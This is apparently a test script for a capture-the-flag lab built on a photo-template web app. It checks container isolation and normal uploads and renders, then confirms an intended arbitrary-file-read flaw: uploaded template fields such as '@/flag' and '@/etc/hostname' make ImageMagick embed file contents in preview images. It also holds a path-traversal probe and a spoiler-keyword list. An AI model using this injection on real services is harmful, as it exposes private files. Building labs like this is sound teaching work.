#!/usr/bin/env bash
set -u -o pipefail

LEVEL_DIR=$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")/.." && pwd)
COMPOSE="$LEVEL_DIR/docker/docker-compose.yaml"
PORT="${LAB_PORT:-18635}"
TIGHT_PORT="${LAB_TIGHT_PORT:-18636}"
FLAG="${LAB_FLAG-}"
[ -n "$FLAG" ] || FLAG="flag{local_$(openssl rand -hex 16)}"
BASE="http://127.0.0.1:$PORT"
TBASE="http://127.0.0.1:$TIGHT_PORT"
export LAB_FLAG="$FLAG"
CONTAINER=""
TCONTAINER=""
TMP=$(mktemp -d)
PASS=0
FAIL=0

cleanup() {
  docker compose -f "$COMPOSE" down -v --remove-orphans >/dev/null 2>&1 || true
  rm -rf "$TMP"
}
trap cleanup EXIT

pass() { PASS=$((PASS+1)); printf "PASS %02d %s\n" "$PASS" "$1"; }
fail() { FAIL=$((FAIL+1)); printf "FAIL %02d %s\n       expected: %s\n       actual: %s\n" "$FAIL" "$1" "$2" "$3"; }
assert_contains() {
  local name="$1" file="$2" expected="$3"
  if grep -Fq -- "$expected" "$file"; then pass "$name"; else fail "$name" "contains $expected" "$(head -c 300 "$file" | tr "\n" " ")"; fi
}
assert_not_contains() {
  local name="$1" file="$2" banned="$3"
  if grep -Fq -- "$banned" "$file"; then fail "$name" "absent: $banned" "$(grep -F -- "$banned" "$file" | head -1)"; else pass "$name"; fi
}
assert_status() {
  local name="$1" expected="$2" actual="$3"
  if [ "$actual" = "$expected" ]; then pass "$name"; else fail "$name" "HTTP $expected" "HTTP $actual"; fi
}

wait_ready() {
  local i
  for i in $(seq 1 120); do
    if curl -fsS "$BASE/" -o "$TMP/wait.html" 2>/dev/null && curl -fsS "$TBASE/" -o "$TMP/wait2.html" 2>/dev/null; then return 0; fi
    sleep 1
  done
  echo "service did not become ready" >&2
  return 1
}

up() {
  docker compose -f "$COMPOSE" down -v --remove-orphans >/dev/null 2>&1 || true
  docker compose -f "$COMPOSE" up -d --build >/dev/null 2>&1 || { echo "compose up failed" >&2; exit 1; }
  CONTAINER=$(docker compose -f "$COMPOSE" ps -q darkroom-35 | head -1)
  TCONTAINER=$(docker compose -f "$COMPOSE" ps -q darkroom-35-tight | head -1)
  wait_ready
}

upload_tpl() { # $1 base $2 jsonfile -> template id
  local loc
  loc=$(curl -fsS -o /dev/null -w "%{redirect_url}" -F "file=@$2" "$1/templates/upload")
  basename "$loc" | sed 's/.*id=//'
}
render() { # $1 base $2 work_id $3 template_id
  curl -fsS -o /dev/null -X POST --data-urlencode "work_id=$2" --data-urlencode "template_id=$3" "$1/render"
}
latest_preview() { # $1 base -> preview file name or empty
  curl -fsS "$1/jobs" | grep -oE '/previews/[0-9-]+\.png' | head -1 | sed 's|/previews/||'
}

########## 准备素材 ##########
printf '%s' '{"name":"sunset-normal","overlay":"Sunset Series","credit":"Darkroom Studio"}' > "$TMP/normal.json"
printf '%s' '{"name":"night-lookup","overlay":"@/flag","credit":"@/flag"}' > "$TMP/crafted.json"
printf '%s' '{"name":"who-lookup","overlay":"@/etc/hostname","credit":"@/etc/hostname"}' > "$TMP/host.json"
printf '%s' '{"name":"gone-lookup","overlay":"@/no/such/file","credit":"x"}' > "$TMP/gone.json"
printf '%s' '{"name":"broken","overlay":123}' > "$TMP/bad.json"
printf '%s' 'not a json at all' > "$TMP/wrong.json"
printf '%s' '<svg width="320" height="200" xmlns="http://www.w3.org/2000/svg"><rect width="320" height="200" fill="#5a3a20"/><circle cx="160" cy="100" r="50" fill="#e0b040"/></svg>' > "$TMP/artwork.svg"
printf 'plain text\n' > "$TMP/notes.txt"

########## 启动 ##########
up

########## 隔离性 ##########
hostip=$(docker inspect -f '{{json .NetworkSettings.Ports}}' "$CONTAINER")
if echo "$hostip" | grep -q '127.0.0.1' && ! echo "$hostip" | grep -q '"HostIp":"0.0.0.0"'; then
  pass "主容器端口仅绑定回环"
else
  fail "主容器端口仅绑定回环" "HostIp=127.0.0.1" "$hostip"
fi
thip=$(docker inspect -f '{{json .NetworkSettings.Ports}}' "$TCONTAINER")
if echo "$thip" | grep -q '127.0.0.1' && ! echo "$thip" | grep -q '"HostIp":"0.0.0.0"'; then
  pass "对照容器端口仅绑定回环"
else
  fail "对照容器端口仅绑定回环" "HostIp=127.0.0.1" "$thip"
fi
priv=$(docker inspect -f '{{.HostConfig.Privileged}}' "$CONTAINER")
[ "$priv" = "false" ] && pass "容器非特权" || fail "容器非特权" "false" "$priv"
mem=$(docker inspect -f '{{.HostConfig.Memory}}' "$CONTAINER")
[ "$mem" != "0" ] && pass "内存上限已设置" || fail "内存上限已设置" "非 0" "$mem"

########## 页面与种子业务 ##########
curl -fsS "$BASE/" -o "$TMP/index.html"
assert_contains "首页作品墙含种子作品" "$TMP/index.html" "dune-evening.png"
assert_contains "首页工作台概况" "$TMP/index.html" "滤镜模板"
curl -fsS "$BASE/templates" -o "$TMP/templates.html"
assert_contains "模板库含种子模板" "$TMP/templates.html" "golden-hour"
curl -fsS "$BASE/works/upload" -o "$TMP/upwork.html"
assert_contains "作品上传页业务文案" "$TMP/upwork.html" "PNG / JPG / SVG"

########## 正常业务 ##########
code=$(curl -s -o /dev/null -w "%{http_code}" -F "file=@$TMP/artwork.svg" "$BASE/works/upload")
assert_status "SVG 作品导入成功" "303" "$code"
curl -fsS "$BASE/works" -o "$TMP/works.html"
assert_contains "作品列表显示 SVG 作品" "$TMP/works.html" "artwork.svg"

tid=$(upload_tpl "$BASE" "$TMP/normal.json")
[ -n "$tid" ] && pass "正常模板上传跳转详情" || fail "正常模板上传跳转详情" "模板 id" "空"
curl -fsS "$BASE/templates/detail?id=$tid" -o "$TMP/tdetail.html"
assert_contains "模板详情显示叠加文字" "$TMP/tdetail.html" "Sunset Series"
assert_contains "模板详情显示署名" "$TMP/tdetail.html" "Darkroom Studio"
svgid=$(curl -fsS "$BASE/works" | grep -oE '/photos/[0-9-]+\.svg' | head -1 | sed 's|/photos/||')
[ -n "$svgid" ] && pass "取回 SVG 作品存储标识" || fail "取回 SVG 作品存储标识" "存储 id" "空"
render "$BASE" "$svgid" "$tid"
pv=$(latest_preview "$BASE")
[ -n "$pv" ] && pass "正常模板渲染产出预览" || fail "正常模板渲染产出预览" "预览文件名" "空"
curl -fsS "$BASE/previews/$pv" -o "$TMP/normal_preview.png"
magic=$(od -An -tx1 -N4 "$TMP/normal_preview.png" | tr -d ' \n')
[ "$magic" = "89504e47" ] && pass "预览为有效 PNG" || fail "预览为有效 PNG" "89504e47" "$magic"
docker cp "$TMP/normal_preview.png" "$CONTAINER:/tmp/np.png"
lab=$(docker exec "$CONTAINER" identify -format '%l' /tmp/np.png)
[ "$lab" = "Darkroom Studio" ] && pass "正常预览署名元数据正确" || fail "正常预览署名元数据正确" "Darkroom Studio" "$lab"
curl -fsS "$BASE/jobs" -o "$TMP/jobs_normal.html"
assert_contains "任务列表显示完成状态" "$TMP/jobs_normal.html" "完成"

########## 负对照 ##########
code=$(curl -s -o /dev/null -w "%{http_code}" -F "file=@$TMP/notes.txt" "$BASE/works/upload")
assert_status "文本作品拒绝" "400" "$code"
code=$(curl -s -o "$TMP/badup.html" -w "%{http_code}" -F "file=@$TMP/wrong.json" "$BASE/templates/upload")
assert_status "非 JSON 模板拒绝" "400" "$code"
assert_contains "非 JSON 模板提示" "$TMP/badup.html" "有效的 JSON"
code=$(curl -s -o /dev/null -w "%{http_code}" -F "file=@$TMP/bad.json" "$BASE/templates/upload")
assert_status "缺字段模板拒绝" "400" "$code"
dd if=/dev/zero of="$TMP/big.png" bs=1M count=17 2>/dev/null
code=$(curl -s -o /dev/null -w "%{http_code}" -F "file=@$TMP/big.png" "$BASE/works/upload")
assert_status "超大作品 413" "413" "$code"
code=$(curl -s -o /dev/null -w "%{http_code}" "$BASE/previews/00000000-0.png")
assert_status "不存在预览 404" "404" "$code"
code=$(curl -s --path-as-is -o /dev/null -w "%{http_code}" "$BASE/photos/../flag")
assert_status "作品路径穿越 404" "404" "$code"

gid=$(upload_tpl "$BASE" "$TMP/gone.json")
render "$BASE" "seed-dune.png" "$gid"
curl -fsS "$BASE/jobs" -o "$TMP/jobs_gone.html"
assert_contains "失效目标渲染失败登记" "$TMP/jobs_gone.html" "gone-lookup"
assert_contains "失效目标状态为失败" "$TMP/jobs_gone.html" "失败"
assert_not_contains "失败登记不泄露目标细节" "$TMP/jobs_gone.html" "/no/such"

########## 预期利用：模板字段间接读取 ##########
cid=$(upload_tpl "$BASE" "$TMP/crafted.json")
[ -n "$cid" ] && pass "差异模板上传成功" || fail "差异模板上传成功" "模板 id" "空"
render "$BASE" "seed-dune.png" "$cid"
pv2=$(latest_preview "$BASE")
[ -n "$pv2" ] && pass "利用渲染产出预览" || fail "利用渲染产出预览" "预览文件名" "空"
curl -fsS "$BASE/previews/$pv2" -o "$TMP/exploit_preview.png"
docker cp "$TMP/exploit_preview.png" "$CONTAINER:/tmp/ep.png"
lab2=$(docker exec "$CONTAINER" identify -format '%l' /tmp/ep.png)
printf '%s' "$FLAG" > "$TMP/flag.expected"
printf '%s' "$lab2" > "$TMP/flag.got"
if cmp -s "$TMP/flag.expected" "$TMP/flag.got"; then
  pass "预览元数据逐字符取回标记内容"
else
  fail "预览元数据逐字符取回标记内容" "$FLAG" "$lab2"
fi
# 可见绘制通道：与容器内同参数字面量渲染逐像素一致
{
  printf 'convert /data/darkroom/photos/seed-dune.png -resize 960x720\\> '
  printf -- '-font DejaVu-Sans -pointsize 28 -fill "#f5f5f5" '
  printf -- "-annotate +24+48 '%s' " "$FLAG"
  printf -- "-set label '%s' " "$FLAG"
  printf '/tmp/expected.png\n'
} > "$TMP/mk_expected.sh"
docker cp "$TMP/mk_expected.sh" "$CONTAINER:/tmp/mk_expected.sh"
docker exec "$CONTAINER" sh /tmp/mk_expected.sh >/dev/null 2>&1
ae=$(docker exec "$CONTAINER" compare -metric AE /data/darkroom/previews/"$pv2" /tmp/expected.png null: 2>&1 || true)
[ "$ae" = "0" ] && pass "预览绘制内容与标记逐像素一致" || fail "预览绘制内容与标记逐像素一致" "AE=0" "$ae"

# 任意文件读取佐证：/etc/hostname
hid=$(upload_tpl "$BASE" "$TMP/host.json")
render "$BASE" "seed-dune.png" "$hid"
pv3=$(latest_preview "$BASE")
lab3=$(docker exec "$CONTAINER" identify -format '%l' /data/darkroom/previews/"$pv3" | tr -d '\n')
hn=$(docker exec "$CONTAINER" hostname)
[ "$lab3" = "$hn" ] && pass "任意文件读取佐证（hostname）" || fail "任意文件读取佐证（hostname）" "$hn" "$lab3"

########## 安全策略对照 ##########
tcid=$(upload_tpl "$TBASE" "$TMP/crafted.json")
render "$TBASE" "seed-dune.png" "$tcid"
curl -fsS "$TBASE/jobs" -o "$TMP/jobs_tight.html"
assert_contains "对照容器渲染登记" "$TMP/jobs_tight.html" "night-lookup"
assert_contains "对照容器渲染失败" "$TMP/jobs_tight.html" "失败"
tpv=$(latest_preview "$TBASE")
[ -z "$tpv" ] && pass "对照容器无预览产出" || fail "对照容器无预览产出" "无" "$tpv"
if docker exec "$TCONTAINER" sh -c "convert /data/darkroom/photos/seed-dune.png -set label '@/flag' /tmp/t.png" 2>"$TMP/tight.err"; then
  fail "对照策略拦截间接读取" "非零退出" "成功执行"
else
  pass "对照策略拦截间接读取"
fi
tnid=$(upload_tpl "$TBASE" "$TMP/normal.json")
render "$TBASE" "seed-dune.png" "$tnid"
tnpv=$(latest_preview "$TBASE")
[ -n "$tnpv" ] && pass "对照容器正常业务可用" || fail "对照容器正常业务可用" "预览文件名" "空"

########## 无剧透扫描 ##########
for p in index.html templates.html upwork.html works.html tdetail.html jobs_normal.html jobs_gone.html badup.html; do
  f="$TMP/$p"
  if grep -Eiq 'CVE|payload|webshell|bypass|exploit|漏洞|flag\{' "$f"; then
    fail "页面无剧透（$p）" "无安全关键词" "$(grep -Eio 'CVE|payload|webshell|bypass|exploit|漏洞|flag\{' "$f" | head -3 | tr "\n" " ")"
  else
    pass "页面无剧透（$p）"
  fi
  assert_not_contains "页面无标记路径（$p）" "$f" "/flag"
done
assert_not_contains "任务页不泄露模板字段" "$TMP/jobs_normal.html" "@/"

########## 重置后复测 ##########
docker compose -f "$COMPOSE" down -v --remove-orphans >/dev/null 2>&1
up
cid2=$(upload_tpl "$BASE" "$TMP/crafted.json")
render "$BASE" "seed-dune.png" "$cid2"
pv4=$(latest_preview "$BASE")
lab4=$(docker exec "$CONTAINER" identify -format '%l' /data/darkroom/previews/"$pv4")
[ "$lab4" = "$FLAG" ] && pass "重置后利用仍成立" || fail "重置后利用仍成立" "$FLAG" "$lab4"

########## 收尾 ##########
docker compose -f "$COMPOSE" down -v --remove-orphans >/dev/null 2>&1
left=$(docker ps -a --filter "name=darkroom-35" -q)
[ -z "$left" ] && pass "测后无残留容器" || fail "测后无残留容器" "无" "$left"
vol=$(docker volume ls -q --filter "name=darkroom35")
[ -z "$vol" ] && pass "测后无残留数据卷" || fail "测后无残留数据卷" "无" "$vol"

printf "\n== 结果：PASS %d，FAIL %d ==\n" "$PASS" "$FAIL"
[ "$FAIL" -eq 0 ]
